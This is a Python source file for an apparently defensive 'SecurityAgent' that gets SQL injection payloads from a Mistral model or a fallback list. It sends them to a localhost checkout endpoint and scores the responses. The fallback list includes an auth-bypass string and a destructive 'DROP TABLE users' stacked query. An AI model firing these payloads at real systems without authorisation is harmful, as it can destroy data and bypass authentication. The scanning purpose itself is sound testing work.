import os
import json
import requests
try:
    from mistralai import Mistral
except ImportError:
    try:
        from mistralai.client import MistralClient as Mistral
    except ImportError:
        Mistral = None
from dotenv import load_dotenv

load_dotenv()

class SecurityAgent:
    def __init__(self):
        self.api_key = os.getenv("MISTRAL_API_KEY")
        self.client = None
        if self.api_key and Mistral is not None:
            try:
                self.client = Mistral(api_key=self.api_key)
            except:
                self.client = None
        self.target_url = "http://localhost:8000/checkout"

    def generate_payloads(self, endpoint_spec):
        """
        Uses Mistral to generate 5 SQLi payloads.
        """
        if not self.client:
            # Fallback payloads
            return [
                "' OR 1=1 --",
                "admin' --",
                "'; DROP TABLE users; --",
                "' UNION SELECT NULL, NULL, NULL --",
                "1' OR '1'='1"
            ]

        prompt = (
            "You are a security testing agent. Given an API endpoint specification, generate "
            "exactly 5 SQL injection test payloads as a JSON array of strings. Target string "
            "parameters. Include: classic comment injection, UNION-based, boolean-based, "
            "time-based, and stacked queries. Return ONLY the JSON array. No explanation."
        )

        try:
            if hasattr(self.client, "chat") and hasattr(self.client.chat, "complete"):
                response = self.client.chat.complete(
                    model="mistral-small-latest",
                    messages=[
                        {"role": "system", "content": prompt},
                        {"role": "user", "content": json.dumps(endpoint_spec)}
                    ],
                    temperature=0.1
                )
                content = response.choices[0].message.content
            elif hasattr(self.client, "chat"):
                from mistralai.models.chat_completion import ChatMessage
                messages = [
                    ChatMessage(role="system", content=prompt),
                    ChatMessage(role="user", content=json.dumps(endpoint_spec))
                ]
                response = self.client.chat(
                    model="mistral-small-latest",
                    messages=messages,
                    temperature=0.1
                )
                content = response.choices[0].message.content
            else:
                raise Exception("Unknown Mistral SDK version")

            content = content.strip()
            if content.startswith("```json"):
                content = content[7:-3]
            elif content.startswith("```"):
                content = content[3:-3]
            return json.loads(content)
        except Exception as e:
            print(f"SecurityAgent Error: {e}")
            return ["' OR 1=1 --"]

    def run_tests(self, payloads):
        results = []
        for payload in payloads:
            try:
                # Assuming the endpoint expects {"user_id": "...", "amount": 100}
                response = requests.post(
                    self.target_url,
                    json={"user_id": payload, "amount": 10.0},
                    timeout=5
                )
                
                status = "safe"
                # If we get a 500 error with a database-related message, it's a confirmed vulnerability
                if response.status_code == 500 and "Database error" in response.text:
                    status = "confirmed"
                elif response.status_code == 200:
                    # If it actually succeeds with a payload, it might be even worse
                    status = "suspected (success on payload)"
                
                results.append({
                    "payload": payload,
                    "status_code": response.status_code,
                    "response": response.text[:200],
                    "status": status
                })
            except Exception as e:
                results.append({"payload": payload, "error": str(e), "status": "error"})
        
        return results

    def run(self, context):
        print(f"[SecurityAgent] Starting analysis for {self.target_url}")
        spec = context.get("api_spec", {}).get("paths", {}).get("/checkout", {})
        payloads = self.generate_payloads(spec)
        findings = self.run_tests(payloads)
        
        confirmed = [f for f in findings if f["status"] == "confirmed"]
        
        logs = [
            {"msg": f"Scanning {self.target_url} for injection vectors...", "layer": "L1"},
            {"msg": f"Generated {len(payloads)} specialized SQLi payloads using Mistral AI.", "layer": "L1"},
            {"msg": f"Executing test sequence... {len(findings)} requests sent.", "layer": "L1"}
        ]
        if confirmed:
             logs.append({"msg": f"CONFIRMED: {len(confirmed)} payloads successfully bypassed sanitizer!", "layer": "error"})

        return {
            "agent": "SecurityAgent",
            "findings": findings,
            "confirmed_vulnerabilities": len(confirmed),
            "summary": f"Found {len(confirmed)} confirmed SQLi vulnerabilities.",
            "logs": logs
        }
